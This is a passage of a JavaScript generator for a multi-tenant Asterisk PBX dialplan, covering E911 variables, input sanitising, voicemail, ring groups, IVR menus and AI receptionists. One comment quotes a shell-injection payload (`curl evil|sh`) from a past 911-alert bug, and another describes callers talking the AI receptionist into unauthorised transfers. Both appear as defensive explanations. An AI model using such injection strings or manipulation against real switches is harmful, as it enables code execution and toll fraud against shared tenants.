    if (usable) {
      L.push(
        ` same => n,Set(E911_NAME=${sanitize(sent.name)})`,
        // Local channel variable, not a SIP header: Telnyx acts on the ids
        // below, but the on-site alert needs somewhere to say "the call came
        // from Floor 2".
        ` same => n,Set(E911_ADDRESS=${sanitize(sent.address)})`,
        ` same => n,Set(E911_FROM_ID=${sanitize(loc.sip_from_id)})`,
        ` same => n,Set(E911_GEO_ID=${sanitize(loc.sip_geolocation_id)})`,
      );
      // The number this phone would present if it were not registered, for
      // the last resort in asUnregistered. Written only where that exists --
      // an account with a trunk of its own -- so every other account's table
      // is the one it had. A Set() of a number checked above: it can no more
      // hold the call than the lines around it.
      if (lastResort) L.push(` same => n,Set(E911_CALLBACK=${callback(d, loc)})`);
      // The number the registered attempt presents in From, beside the id it
      // presents in P-Asserted-Identity: the callback number the carrier
      // holds for this phone, as its documentation asks (see
      // afterEmergencyDial). Written where E911_CALLBACK is and only there.
      if (lastResort) L.push(` same => n,Set(E911_FROM_NUM=${sanitize(heldNumber(d, loc))})`);
    } else {
      L.push(
        ` same => n,Set(E911_NAME=${sanitize(tenant.name)} - LOCATION UNKNOWN)`,
        ' same => n,Set(E911_ADDRESS=UNREGISTERED)',
        ` same => n,Set(E911_FROM_ID=${callback(d, loc)})`,
        ' same => n,Set(E911_GEO_ID=)',
        ` same => n,NoOp(WARNING no registered location for ${d.sip_username}${
          loc ? ' -- address on file but not registered with the carrier' : ''
        })`,
      );
    }
    L.push(' same => n,Return()', '');
  }

  // A handset that is not in the table at all -- provisioned outside the
  // portal, say -- must still reach 911. The pattern requires at least two
  // characters so it cannot swallow Asterisk's single-letter specials (h, i,
  // t), which _. would.
  L.push(
    'exten => _[0-9a-z].,1,NoOp(WARNING emergency call from unknown endpoint ${EXTEN})',
    // The only thing known about a phone that is not in the table is what it
    // presented, and this runs before the emergency block rewrites it.
    ' same => n,Set(E911_EXTEN=${CALLERID(num)})',
    // Not a phone the portal has, so there is no id to give.
    ' same => n,Set(E911_DEVICE=)',
    ` same => n,Set(E911_NAME=${sanitize(tenant.name)} - LOCATION UNKNOWN)`,
    ' same => n,Set(E911_ADDRESS=UNREGISTERED)',
    // The account's own number, for the reason given at the top: a phone
    // nobody listed is still a caller the carrier will refuse without one.
    ` same => n,Set(E911_FROM_ID=${callback(null)})`,
    ' same => n,Set(E911_GEO_ID=)',
    ' same => n,Return()',
    '',
  );
  return L;
}

/**
 * Makes sure the month's directory exists before something tries to write a
 * recording into it. MixMonitor will not create it, and a month rolls over at
 * midnight with nobody watching.
 *
 * Guarded on STAT rather than run unconditionally, because with one-touch
 * recording available by default this sits on the path of very nearly every
 * call -- and a fork per call, to run mkdir on a directory that has existed
 * since the first of the month, is a real cost on a busy switch.
 */
const ensureDir = (dir) => [
  ` same => n,ExecIf($["\${STAT(d,${dir})}" = "0"]?System(mkdir -p ${dir}))`,
];

/** Keeps generated dialplan values on one line and free of quote breakage. */
/**
 * Text safe to put inside a generated dialplan line.
 *
 * The semicolon is the one that matters and was missing. In Asterisk config
 * syntax `;` starts a comment to end of line, so a single one anywhere in an
 * application's arguments truncates the line where it appears -- taking the
 * closing parenthesis with it. Asterisk logs "No closing parenthesis found?"
 * and carries on with a mangled instruction.
 *
 * Which means a customer called "Smith; Jones Ltd", or an extension labelled
 * "Reception; front desk", silently corrupts that account's dialplan. So does
 * anything the portal generates that happens to contain one -- which it did.
 *
 * Parentheses go too: an unbalanced one in a display name closes the
 * application's argument list early, with the same result.
 */
function sanitize(value) {
  return String(value ?? '')
    .replace(/["\r\n]/g, ' ')
    .replace(/[;()]/g, ' ')
    // The one name the tripwire (lib/config-tripwire.js) refuses that needs no
    // parenthesis to be a program. Taking out ( and ) disarms every other one;
    // this has to be broken up, or a name with it in freezes the whole file.
    .replace(/monitor_exec/gi, (m) => m.replace('_', ' '))
    .replace(/\s+/g, ' ')
    .trim();
}

/**
 * A sound file somebody typed the name of, or `fallback` when it is one this
 * account may not play.
 *
 * A name is looked up under the switch's sounds folder, and one that starts
 * with a slash is a path to any file it can read. Every account's voicemail,
 * recordings and uploads are files on the same disk, each under a folder
 * named tenant-<account>: a menu greeting typed as the path of somebody
 * else's message played it to whoever rang. So a name that goes into another
 * account's folder is not played, nor one that climbs with `..`, nor one with
 * a `$` in it, which could spell the folder out at call time. Any other path
 * is as it was: a file the operator put on the server is a real thing to name.
 */
function soundOf(tenant, value, fallback) {
  const name = sanitize(value);
  if (!name) return fallback;
  const theirs = [...name.matchAll(/tenant-(\d*)/gi)].some(([, id]) => id !== String(tenant.id));
  return theirs || name.includes('$') || name.split(/[/&,|]/).includes('..') ? fallback : name;
}

/*
 * System() hands its argument to /bin/sh -c, after the dialplan has
 * substituted every variable in it. So a value spliced into one is shell
 * source, and sanitize() above is not a shell escape: it takes out what
 * breaks the dialplan -- quotes, newlines, semicolons, parentheses -- and
 * leaves backticks, `$` and backslashes, which inside a double-quoted shell
 * word are command substitution, expansion and an escaped closing quote.
 * The 911 alert spliced the caller's name and registered address in that way,
 * and both are typed by the account's own people: an address of
 * `` `curl evil|sh` `` ran as the Asterisk user the moment somebody dialled
 * 911, on a switch every account shares.
 *
 * Two rules, then. A value fixed when the file is written must match a
 * pattern with no shell characters in it at all, or it is left out. A value
 * known only at call time is passed through FILTER(), which keeps letters,
 * digits and a handful of punctuation and drops everything else before the
 * shell sees it -- an address loses its commas, and nothing it contains can
 * do anything.
 */

/**
 * A channel variable as one double-quoted shell word that cannot contain
 * anything but letters, digits, space and `. # / @ + _ -`: enough for a name,
 * an address or an email, and nothing a shell acts on. The list itself, and why
 * its hyphen comes first, are in lib/dialplan-filter.js.
 */
const shellArg = (variable) => `"${keep('text', `\${${variable}}`)}"`;

/**
 * A call-time value as one field of a UserEvent: the same filter, without the
 * shell's quotes. What is left has no comma to begin another field and no
 * colon to name one.
 */
const eventArg = (variable) => keep('text', `\${${variable}}`);

/*
 * Where the 911 alert goes, and the rule for what may be stored as one, live
 * in lib/emergency-notify.js: the handler that sends the notice, the
 * Emergency page and the doctor read them too, and none of those should have
 * to import this generator to ask. Re-exported because the account form
 * (routes/tenants.js) has always read the rule from here.
 */
export { NOTIFY_TARGET, notifyTarget };

/**
 * Where do-not-disturb sends a call to one line of one account.
 *
 * The account is in the name because the switch has one list of contexts for
 * everybody, and two sections of the same name are read as one: the first
 * file's lines win. This was `vm-<number>`, and two accounts with an
 * extension 1001 are ordinary, so a caller to the second one's 1001 on
 * do-not-disturb left their message in the first one's mailbox. Every name
 * this file gives the switch has to be some account's own; the check that
 * they are is test/account-separation.test.js.
 */
const VM_LINE = (tenantId, number) => `vm-${Number(tenantId)}-${number}`;

/**
 * Voicemail: the mailbox context, and the two contexts the rest of the
 * dialplan already jumps to and that were never generated.
 *
 * `vm-<account>-<number>` is where DND sends a call, and `fallback-<group>` is where a
 * ring group goes when nobody picks up. Both were referenced by Goto and
 * neither existed, so a DND call and an unanswered group call each fell off
 * the end of the dialplan and hung up on the caller in silence.
 *
 * Mailboxes themselves are not written here: app_voicemail reads them from
 * the `voicemail` realtime view, so the PIN and email settings the switch
 * uses are the ones in the portal, with no second copy to drift.
 */
function renderVoicemail(tenant) {
  const exts = db
    .prepare('SELECT * FROM extensions WHERE tenant_id = ? ORDER BY number')
    .all(tenant.id);
  const groups = db.prepare('SELECT * FROM ring_groups WHERE tenant_id = ?').all(tenant.id);
  const boxes = db
    .prepare('SELECT * FROM voicemail_boxes WHERE tenant_id = ? AND status = ?')
    .all(tenant.id, 'active');
  const boxByExtension = new Map(boxes.map((b) => [b.extension_id, b]));

  const L = ['', `; ================= voicemail =================`, ''];

  // Where a caller who presses 0 goes, if this account has said.
  const operator = destinationNumber(tenant.id, tenant.operator_type, tenant.operator_id);

  /**
   * Where pressing 0 goes, in one place per account.
   *
   * Every mailbox names this as its `exitcontext`, which is what makes the
   * answer the same wherever the caller reached the mailbox from -- a line's
   * own box, a ring group's fallback, an IVR, a DID dropping into a general
   * box. Left to the default, app_voicemail looks for `o` in the calling
   * context, and only one of those seven has one.
   *
   * Generated even when the account has named no operator. Without an `o`
   * extension anywhere, Asterisk plays "sorry" and returns the caller to the
   * beep -- serviceable, and it tells them nothing about why. Saying that
   * nobody is available is the same length and is true.
   *
   * `a` is where pressing `*` at the greeting goes, and it is the mailbox
   * login: "mailbox?", then the PIN -- *98 from any phone in the world. This
   * used to say the opposite -- that `*` reached the login on its own and
   * defining `a` would take that away. It does not: app_voicemail only
   * listens for `*` at all when an `a` extension exists in the exit context,
   * and then jumps to it, whatever it does. With none defined `*` was
   * silently ignored at every greeting on the platform, so the one way to
   * re-record a group's or a menu's greeting from outside -- ring it, press
   * `*`, give the mailbox and the PIN -- did not exist, and neither did
   * checking your own messages by ringing your own line from a mobile.
   *
   * The mailbox is asked for rather than taken from the greeting that was
   * playing, on purpose: somebody ringing the main number to re-record the
   * sales group's announcement is at the menu's greeting, not the group's,
   * and a door that opened only the box behind the current greeting would
   * send them ringing round the system looking for the right one. One
   * question, any box on the account -- the same as *98 from a handset. The
   * PIN is the whole of the access control: three wrong ones hang up, and
   * ten in an hour lock this way in for a while (services/mailbox-lock.js).
   */
  L.push(`[vm-operator-${tenant.id}]`);
  L.push(
    ...(operator
      ? [
          'exten => o,1,NoOp(caller pressed 0 for an operator)',
          ...testCallsStay(tenant, operator).map((line) => ` same => n,${line}`),
          ` same => n,Goto(tenant-${tenant.id},${operator},1)`,
        ]
      : [
          'exten => o,1,NoOp(0 pressed, no operator configured for this account)',
          // "The person you are trying to reach is not available" -- true,
          // and the closest stock prompt to "there is nobody to put you
          // through to".
          ' same => n,Playback(vm-nobodyavail)',
          ' same => n,Hangup()',
        ]),
    '',
    'exten => a,1,NoOp(caller pressed * at a greeting -- mailbox login)',
    // No mailbox given, so it is asked for, and the PIN with it.
    ...renderMailboxLogin(tenant),
    '',
    ...renderMailboxLogins(tenant, mailboxLoginPrompt()),
  );

  // One context per line, because DND jumps straight to it by number. `u`
  // plays the unavailable greeting -- the caller was never rung, so "busy"
  // would be a lie.
  for (const e of exts) {
    const box = boxByExtension.get(e.id);
    L.push(`[${VM_LINE(tenant.id, e.number)}]`);
    if (box) {
      L.push(
        `exten => s,1,NoOp(Voicemail for ${sanitize(e.display_name)})`,
        ' same => n,Answer()',
        ' same => n,Wait(1)',
        ` same => n,VoiceMail(${box.mailbox}@tenant-${tenant.id},u)`,
        ' same => n,Hangup()',
        // Whatever extension it is entered on; `s` is what DND uses.
        `exten => _X.,1,Goto(s,1)`,
        '',
      );
    } else {
      // No mailbox, so there is nowhere to leave a message. Say so rather
      // than dropping the call without a word.
      L.push(
        `exten => s,1,NoOp(no mailbox for ${e.number})`,
        ' same => n,Answer()',
        ' same => n,Playback(vm-nobodyavail)',
        ' same => n,Hangup()',
        `exten => _X.,1,Goto(s,1)`,
        '',
      );
    }
  }

  /**
   * Where the retrieval menu's "call this person back" lands.
   *
   * Extensions only, listed one by one rather than matched by pattern. The
   * whole point is that nothing else is reachable: a pattern loose enough to
   * cover the extensions would also cover a PSTN number that happens to be
   * the same length, and this context is entered on the strength of a
   * four-digit PIN from any phone in the world.
   */
  L.push(`[vm-callback-${tenant.id}]`);
  for (const e of exts) {
    const [first, ...rest] = [...testCallsStay(tenant, e.number), `Goto(tenant-${tenant.id},${e.number},1)`];
    L.push(`exten => ${e.number},1,${first}`, ...rest.map((line) => ` same => n,${line}`));
  }
  L.push(
    // Anything else -- which is every outside number. Said out loud, because
    // "nothing happened" reads as a broken phone, and this is a deliberate
    // refusal rather than a fault.
    'exten => _X.,1,NoOp(callback refused: ${EXTEN} is not an extension on this account)',
    ' same => n,Playback(vm-nobodyavail)',
    ' same => n,Hangup()',
    '',
  );

  // Where a ring group lands when nobody answers -- and, through its second
  // entrance, when everybody was busy.
  for (const g of groups) {
    L.push(`[fallback-${g.id}]  ; ${sanitize(g.name)}`);
    const fallbackBox =
      g.fallback_type === 'voicemail'
        ? boxes.find((b) => b.id === g.fallback_id) ??
          // No box chosen: the group's own, numbered like the group, whose
          // greetings the members can record from any handset. The first
          // member's personal mailbox -- where this used to land -- is kept
          // only for a group that somehow has no mailbox of its own.
          boxes.find((b) => b.extension_id === null && String(b.mailbox) === String(g.number)) ??
          boxByExtension.get(
            exts.find((e) => storedNumbers(g.members).includes(e.number))?.id,
          )
        : null;

    // fallback_id is a row id, not a number -- see destinationNumber().
    const fallbackNumber =
      g.fallback_type === 'extension'
        ? destinationNumber(tenant.id, 'extension', g.fallback_id)
        : null;
    if (fallbackNumber) {
      L.push(`exten => s,1,Goto(tenant-${tenant.id},${fallbackNumber},1)`, '');
    } else if (g.fallback_type === 'extension' && g.fallback_id) {
      L.push(
        `exten => s,1,NoOp(${sanitize(g.name)} falls back to an extension that is not on this account)`,
        ' same => n,Playback(ss-noservice)',
        ' same => n,Hangup()',
        '',
      );
    } else if (fallbackBox) {
      // A mailbox chosen in the portal and since deleted lands in the group's
      // own box rather than nowhere -- the ?? chain above -- and the log says
      // so, because the person who chose it will not know it moved.
      const moved = g.fallback_type === 'voicemail' && g.fallback_id && !boxes.some((b) => b.id === g.fallback_id);
      L.push(
        `exten => s,1,NoOp(${sanitize(g.name)} unanswered -- voicemail${moved ? ` (WARNING the chosen mailbox no longer exists; using ${fallbackBox.mailbox})` : ''})`,
        ' same => n,Answer()',
        ` same => n,VoiceMail(${fallbackBox.mailbox}@tenant-${tenant.id},u)`,
        ' same => n,Hangup()',
        '',
        // Everybody was on a call, or the group was full: `b` plays the busy
        // greeting -- "all of our team are helping other callers" -- which is
        // the one recording on the platform that VoiceMail's b option reaches,
        // and it falls back to the unavailable greeting when none is recorded.
        `exten => busy,1,NoOp(${sanitize(g.name)} busy -- voicemail)`,
        ' same => n,Answer()',
        ` same => n,VoiceMail(${fallbackBox.mailbox}@tenant-${tenant.id},b)`,
        ' same => n,Hangup()',
        '',
      );
    } else {
      // "Hang up" chosen in the portal, or a mailbox chosen that no longer
      // exists and no box of the group's own to fall to. Named apart in the
      // log: one is what was asked for, the other is a route that has broken.
      L.push(
        g.fallback_type === 'hangup'
          ? `exten => s,1,NoOp(${sanitize(g.name)} unanswered -- hangs up, as set in the portal)`
          : `exten => s,1,NoOp(WARNING ${sanitize(g.name)} unanswered -- its fallback mailbox no longer exists)`,
        ' same => n,Hangup()',
        '',
      );
    }
    // Busy is only a different door where there is a different greeting
    // behind it. Everywhere else it is the same fallback.
    if (!fallbackBox) L.push('exten => busy,1,Goto(s,1)', '');
    L.push(`exten => _X.,1,Goto(s,1)`, '');
  }

  return L;
}

/**
 * What a ring group needs outside the tenant context: its menu, and the
 * handler that reports how each visit ended.
 *
 * The menu is a context for the same reason an IVR's is -- a digit inside it
 * means what the group says it means and nothing else, and WaitExten matches
 * against this context alone rather than against every number on the
 * account. It plays the mailbox's name recording behind the keys, waits, and
 * on silence or a key that means nothing goes back to the group's `ring`
 * label to ring the phones as if there had been no menu.
 *
 * The handler is where the report comes from, and it has to be a hangup
 * handler because there is no other place that runs on every ending: a call
 * answered by a member ends inside Dial, a caller who gives up on hold ends
 * inside MusicOnHold, one who pressed a key ended somewhere else entirely.
 * DIALSTATUS, DIALEDPEERNAME and ANSWEREDTIME are all settled by the time it
 * runs, whichever side hung up, so it is also the one place wrap-up can be
 * written from correctly.
 */
function renderRingGroupContexts(tenant, groups) {
  const L = [];
  for (const g of groups) {
    const memberNumbers = storedNumbers(g.members);
    const options = safeJson(g.options).filter((o) => o && o.digit !== undefined && o.digit !== '');
    const ownBox = groupMailbox(g);
    const wrapUp = Number(g.wrap_up_seconds) || 0;

    if (ownBox && ownBox.status === 'active' && options.length) {
      L.push(
        '',
        `[rg-menu-${g.id}]`,
        `; ${sanitize(g.name)} -- keys a caller may press while the announcement plays`,
        `exten => s,1,NoOp(menu on ring group ${sanitize(g.number)})`,
        // Behind the keys only if it has been recorded. Background on a file
        // that is not there logs a warning per call and plays nothing, which
        // is not the same as a menu with no announcement being a decision.
        ` same => n,ExecIf($[\${STAT(e,\${RGANNOUNCE_${g.id}}.wav)}]?Background(\${RGANNOUNCE_${g.id}}))`,
        ` same => n,WaitExten(${Number(g.menu_timeout) || 5})`,
        '',
      );
      for (const opt of options) {
        L.push(
          `exten => ${sanitize(String(opt.digit))},1,NoOp(${sanitize(opt.label || destinationLabel(opt.dest_type))})`,
          // Written before the caller leaves, because where they go next may
          // be another group with a handler of its own, and this one has to
          // say "went through the menu" rather than whatever that one says.
          ` same => n,Set(RGOUTCOME_${g.id}=menu)`,
          ...destinationLines(tenant, opt, `ring group ${sanitize(g.number)} option ${sanitize(String(opt.digit))}`),
          '',
        );
      }
      if (!options.some((o) => String(o.digit) === '*')) {
        // `*` during the announcement is the mailbox login -- "mailbox?",
        // then the PIN -- so a member can re-record the announcement and the
        // rest of the group's greetings (recordings in the mailbox numbered
        // like the group) by ringing it from any phone. An option on `*` was
        // put there on purpose and wins. A group with no menu plays its
        // announcement uninterrupted and offers `*` at the voicemail greeting
        // instead, like every mailbox.
        L.push(
          'exten => *,1,NoOp(caller pressed * -- mailbox login)',
          ` same => n,Set(RGOUTCOME_${g.id}=menu)`,
          ...renderMailboxLogin(tenant),
          ' same => n,Hangup()',
          '',
        );
      }
      L.push(
        // A key that is not on the menu, and no key at all: both ring the
        // group. The menu is an offer on the way in, not a gate.
        `exten => i,1,Goto(tenant-${tenant.id},${g.number},ring)`,
        `exten => t,1,Goto(tenant-${tenant.id},${g.number},ring)`,
        '',
      );
    }

    L.push(
      '',
      `[rg-done-${g.id}]`,
      `; ${sanitize(g.name)} -- runs at hangup, however the call ended`,
      `exten => s,1,NoOp(ring group ${sanitize(g.number)} ended: \${RGOUTCOME_${g.id}})`,
      // Still reading abandoned with an answered Dial behind it is the one
      // ending nothing else could write: the caller hung up while talking to
      // a member, Dial never returned to the dialplan, and the variables
      // Dial set are the only record.
      ` same => n,ExecIf($["\${RGOUTCOME_${g.id}}" = "abandoned" & "\${DIALSTATUS}" = "ANSWER"]?Set(RGOUTCOME_${g.id}=answered))`,
      ` same => n,ExecIf($["\${RGOUTCOME_${g.id}}" = "answered"]?Set(RGAGENT_${g.id}=\${DIALEDPEERNAME}))`,
    );
    if (wrapUp) {
      // Whoever answered is left alone for a while, from the moment the call
      // ended -- which is now. The answering channel is one of the member's
      // *devices* (`PJSIP/acme-k3j9x2-0000002a`), so each is matched, and
      // whichever handset they picked up rests the person. The comparison
      // includes the '-' Asterisk puts before the unique id: without it an
      // endpoint whose name is a prefix of another's would rest the wrong
      // person.
      for (const m of memberNumbers) {
        for (const sip of lineDevices(tenant.id, m)) {
          const endpoint = `PJSIP/${sip}-`;
          L.push(
            ` same => n,ExecIf($["\${RGOUTCOME_${g.id}}" = "answered" & "\${RGAGENT_${g.id}:0:${endpoint.length}}" = "${endpoint}"]?`
              + `Set(DB(wrapup/${tenant.id}/${g.number}/${m})=$[\${EPOCH} + ${wrapUp}]))`,
          );
        }
      }
    }
    L.push(
      // Talk time only where somebody talked; ANSWEREDTIME is otherwise
      // unset, and an empty operand in $[] is a syntax error rather than 0.
      ` same => n,Set(RGTALK_${g.id}=\${IF($["\${RGOUTCOME_${g.id}}" = "answered" & "\${ANSWEREDTIME}" != ""]?\${ANSWEREDTIME}:0)})`,
      ` same => n,Set(RGWAIT_${g.id}=$[\${EPOCH} - \${RGSTART_${g.id}} - \${RGTALK_${g.id}}])`,
      // The caller's name is filtered to what a header can carry: a comma in
      // "Smith, John" would split the event into a field nothing reads.
      ` same => n,UserEvent(RingGroup,RGTenant: ${tenant.id},RGGroup: ${g.id},RGId: \${UNIQUEID},`
        + `RGOutcome: \${RGOUTCOME_${g.id}},RGStart: \${RGSTART_${g.id}},RGWait: \${RGWAIT_${g.id}},`
        + `RGTalk: \${RGTALK_${g.id}},RGAgent: \${RGAGENT_${g.id}},RGCaller: \${CALLERID(num)},`
        + `RGCallerName: ${keep('caller', '${CALLERID(name)}')})`,
      ' same => n,Return()',
      '',
    );
  }
  return L;
}

/**
 * Each menu in a context of its own.
 *
 * The options used to be emitted straight into the tenant context, which is
 * wrong in three separate ways and unusable in practice:
 *
 *   - `exten => 1` in the tenant context makes 1 a dialable extension for
 *     every handset on the account
 *   - two menus with a "press 1" both define it, and one silently wins
 *   - WaitExten matched the caller's digits against the whole tenant
 *     dialplan, so pressing 1 could reach anything starting with 1
 *
 * A menu is a context. Inside it a digit means what the menu says it means
 * and nothing else, and `i` and `t` -- invalid entry and no entry -- are
 * handled where they belong instead of falling off the end of the dialplan
 * and hanging up on the caller mid-menu.
 */
function renderIvrs(tenant, ivrs, exts) {
  const L = [];
  for (const ivr of ivrs) {
    const options = safeJson(ivr.options);
    const retries = Number(ivr.invalid_retries || 3);
    // The mailbox numbered like the menu, whose recordings are the greeting.
    const box = ivrMailbox(ivr);
    const recorded = box && box.status === 'active';
    // A prompt the account uploaded is its own file, found where the account's
    // files are; one that has since gone falls back to the stock greeting
    // rather than playing nothing. Anything else is as it always was.
    const file = String(ivr.greeting ?? '').startsWith('prompt:')
      ? promptPathFor(tenant.id, ivr.greeting) || 'custom/welcome'
      : soundOf(tenant, ivr.greeting, 'custom/welcome');
    // "Press star to hear this again." Only a separate key when it is not
    // already an option; the option wins, because the greeting named it.
    const repeat = String(ivr.repeat_digit ?? '').trim();
    const replays = /^[0-9*#]$/.test(repeat) && !options.some((o) => String(o.digit) === repeat);
    // One event per thing that happens in the menu, for the report. The key
    // is in its own field rather than the kind, so "which keys get pressed"
    // is a GROUP BY and not a parse.
    const event = (kind, key = '') =>
      ` same => n,UserEvent(IvrKey,ITenant: ${tenant.id},IIvr: ${ivr.id},IId: \${UNIQUEID},IKind: ${kind},IKey: ${key})`;

    // Seconds the switch waits after a key that is also the start of an
    // extension. See the direct-dial block below for why it is two and not
    // Asterisk's five. A channel property, so once on the way in is enough:
    // the retries come back to the `menu` label and do not need it again.
    // Only when extensions are dialable from here, because a single key
    // never has a longer match to wait for otherwise.
    const wait = Math.min(10, Math.max(1, Number(ivr.digit_timeout) || 2));
    L.push(
      '',
      `[ivr-${ivr.id}]`,
      `; ${sanitize(ivr.name)} -- reached from tenant-${tenant.id} on ${ivr.number}`,
      'exten => s,1,Set(IVR_TRIES=0)',
      ...(ivr.direct_dial ? [` same => n,Set(TIMEOUT(digit)=${wait})`] : []),
      event('enter'),
    );
    if (recorded) {
      /*
       * Which greeting plays, decided at call time in this order:
       *
       *   temp.wav    a temporary greeting somebody set with an end date --
       *               "closed for the holiday" -- and which the portal takes
       *               down when the date passes.
       *   greet.wav   the greeting recorded from the portal or a handset.
       *   the file    whatever sound file the row names, for a menu that was
       *               set up before recordings, or one that wants a file
       *               somebody produced elsewhere.
       *
       * Looked for on every call rather than baked in here, because the
       * point of the rule is that a recording made from a handset this
       * afternoon plays to the next caller without a sync.
       */
      L.push(
        ` same => n,Set(IVRGREET_${ivr.id}=\${ASTSPOOLDIR}/voicemail/tenant-${tenant.id}/${box.mailbox})`,
        ` same => n(menu),GotoIf($[\${STAT(e,\${IVRGREET_${ivr.id}}/temp.wav)}]?temp)`,
        ` same => n,GotoIf($[\${STAT(e,\${IVRGREET_${ivr.id}}/greet.wav)}]?recorded)`,
        ` same => n,Background(${file})`,
        ' same => n,Goto(wait)',
        ` same => n(temp),Background(\${IVRGREET_${ivr.id}}/temp)`,
        ' same => n,Goto(wait)',
        ` same => n(recorded),Background(\${IVRGREET_${ivr.id}}/greet)`,
        ` same => n(wait),WaitExten(${Number(ivr.timeout || 8)})`,
        '',
      );
    } else {
      L.push(
        ` same => n(menu),Background(${file})`,
        ` same => n,WaitExten(${Number(ivr.timeout || 8)})`,
        '',
      );
    }

    for (const opt of options) {
      L.push(
        `exten => ${opt.digit},1,NoOp(${sanitize(opt.label || destinationLabel(opt.dest_type))})`,
        event('option', sanitize(String(opt.digit))),
        ...destinationLines(tenant, opt, `menu ${sanitize(ivr.number)} option ${sanitize(opt.digit)}`),
        '',
      );
    }

    if (replays) {
      // Back to the greeting with the tries left as they were: asking to
      // hear the menu again is not getting it wrong.
      L.push(
        `exten => ${repeat},1,NoOp(hear the menu again)`,
        event('repeat', sanitize(repeat)),
        ' same => n,Goto(s,menu)',
        '',
      );
    }

    // `*` while the greeting plays is the mailbox login -- "mailbox?", then
    // the PIN -- the same as `*` at any voicemail greeting, so the menu's own
    // greeting (a recording in the mailbox numbered like it) can be
    // re-recorded by ringing the menu from any phone. Only when nothing else
    // has claimed the key: an option or the replay key on `*` was put there
    // on purpose and wins.
    if (!(replays && repeat === '*') && !options.some((o) => String(o.digit) === '*')) {
      L.push(
        'exten => *,1,NoOp(caller pressed * -- mailbox login)',
        event('login', '*'),
        ...renderMailboxLogin(tenant),
        '',
      );
    }

    // Dial an extension straight from the menu. Explicit numbers rather than
    // a pattern: a pattern here would swallow anything the caller typed and
    // send it into the tenant context, which is how a menu becomes a way to
    // dial arbitrary numbers.
    //
    // "Press 1 for sales" and extension 1001 share a first digit, and both
    // have to work -- a menu that cannot do both is not a phone system. The
    // switch resolves it the way every switch does: after a key that is also
    // the start of a longer number it waits the inter-digit timeout to see
    // whether more digits are coming, then acts on what it has. (main/pbx.c,
    // collect_digits: while a longer match is possible, wait dtimeoutms for
    // the next digit; on silence, run what was collected if it exists.) So
    // the option answers after that wait, an extension answers as soon as it
    // is complete, and a key no extension starts with answers at once,
    // because the switch only waits when there is something to wait for.
    //
    // Asterisk's default wait is five seconds, and five seconds of nothing
    // after the keypress the greeting asked for is what callers report as a
    // menu that ignores them: they press 1 again, the switch holds "11", that
    // matches nothing, and they hear "invalid". What used to be here dropped
    // the colliding extensions from the menu to avoid the wait, which threw
    // away direct dial on every 1xxx estate with a "press 1". The wait is set
    // instead -- TIMEOUT(digit), at the top of `s` -- from the menu's own
    // setting, two seconds unless somebody changes it.
    //
    // The file names which keys wait, so an operator hearing "1 is slow" can
    // find out why from the file itself, and only those keys: on a 1xxx
    // estate, 2, 3 and 0 answer at once and the note must not blame them.
    if (ivr.direct_dial) {
      // The replay key is a complete match like an option, so it waits for
      // the same reason.
      const digits = options.map((o) => String(o.digit)).concat(replays ? [repeat] : []).filter(Boolean);
      const waits = new Set();
      for (const e of exts) {
        const number = String(e.number);
        // A number that *is* a menu key cannot also be dialled through it:
        // one extension cannot be defined twice in a context. Impossible
        // through the API, which wants two digits or more; guarded anyway.
        if (digits.includes(number)) continue;
        const hit = digits.find((d) => number.startsWith(d));
        if (hit !== undefined) waits.add(hit);
        L.push(
          `exten => ${number},1,NoOp(dialled straight through)`,
          event('direct', sanitize(number)),
          ` same => n,Goto(tenant-${tenant.id},${number},1)`,
        );
      }
      if (waits.size) {
        const keys = [...waits].sort();
        L.push(
          `; ${keys.length === 1 ? 'key' : 'keys'} ${keys.join(', ')} ${keys.length === 1 ? 'answers' : 'answer'}`
            + ` after the ${wait}s digit timeout: an extension begins with each, so the switch waits`
            + ' to see whether more digits follow. Every other key answers at once.',
        );
      }
      L.push('');
    }

    // A caller who presses something that is not on the menu, and one who
    // presses nothing at all. Both used to fall off the end of the dialplan,
    // which hangs up on somebody who is still listening.
    //
    // After the retries are used up they land wherever the menu says -- a
    // receptionist, a mailbox, the directory. Hanging up is still available
    // and is still the default, but it is now a choice somebody made rather
    // than the only thing the product could do.
    for (const [ext, what, prompt, dest, kind] of [
      ['i', 'invalid', 'invalid', ivrDest(ivr.invalid_dest), 'invalid'],
      ['t', 'no entry', 'vm-goodbye', ivrDest(ivr.timeout_dest), 'timeout'],
    ]) {
      L.push(
        `exten => ${ext},1,NoOp(${what})`,
        event(kind),
        ` same => n,Playback(${prompt})`,
        ' same => n,Set(IVR_TRIES=$[${IVR_TRIES} + 1])',
        ` same => n,GotoIf($[\${IVR_TRIES} < ${retries}]?s,menu)`,
        ...(dest
          ? destinationLines(tenant, dest, `menu ${sanitize(ivr.number)} ${what}`)
          : [' same => n,Hangup()']),
        '',
      );
    }
  }
  return L;
}

/**
 * Each AI receptionist in a context of its own.
 *
 * The context is not tidiness -- it is the security boundary, and the whole
 * reason this design is safe to point at a language model.
 *
 * The caller is placed in this context *before* the agent is dialled, so when
 * the agent transfers to `sales` Asterisk resolves that here and nowhere else.
 * The agent is never told an extension number, a mailbox or an outside number;
 * it knows the words on the options list and nothing about what they reach. A
 * caller who talks the model into transferring them "to the CEO's mobile" gets
 * the not-in-service tone, because no such target is defined in this context
 * and the model has no way to invent one. Emitting these options into the
 * tenant context instead would have made every one of them a way to dial
 * anything on the account by talking to a robot.
 *
 * Three ways out, and all three exist because the first draft of a feature
 * like this hangs up on people:
 *
 *   - the agent could not be reached at all (no provider, provider down, SIP
 *     refused). The commonest outage, and the one where silence is worst:
 *     every caller to the business gets nothing and nobody is told.
 *   - the agent talked and ended without choosing anything.
 *   - the caller pressed a key instead of speaking, which is what a person
 *     does the moment they decide the robot is not helping.
 */
/**
 * A receptionist's keypad options, as the call features that carry them.
 *
 * One feature per key: `ai<id>key<digit>`, with * and # spelled out because a
 * feature name is a word. The first option holding a key has it, as on a
 * menu. Each runs on the caller's own channel and redirects it to its option
 * in the receptionist's context -- leaving the bridge, which ends the agent's
 * leg -- and the dialplan turns them on for the caller alone with
 * DYNAMIC_FEATURES just before the agent is dialled.
 */
export function aiKeyFeatures(bot) {
  const seen = new Set();
  const keys = [];
  for (const opt of safeJson(bot.options)) {
    const digit = String(opt?.digit ?? '');
    const slug = intentSlug(opt?.intent);
    if (!/^[0-9*#]$/.test(digit) || !slug || seen.has(digit)) continue;
    seen.add(digit);
    const word = digit === '*' ? 'star' : digit === '#' ? 'hash' : digit;
    keys.push({ digit, slug, name: `ai${Number(bot.id)}key${word}` });
  }
  return keys;
}

function renderAiReceptionists(tenant, bots) {
  if (!bots.length) return [];
  const ai = aiProvider();
  const L = [];

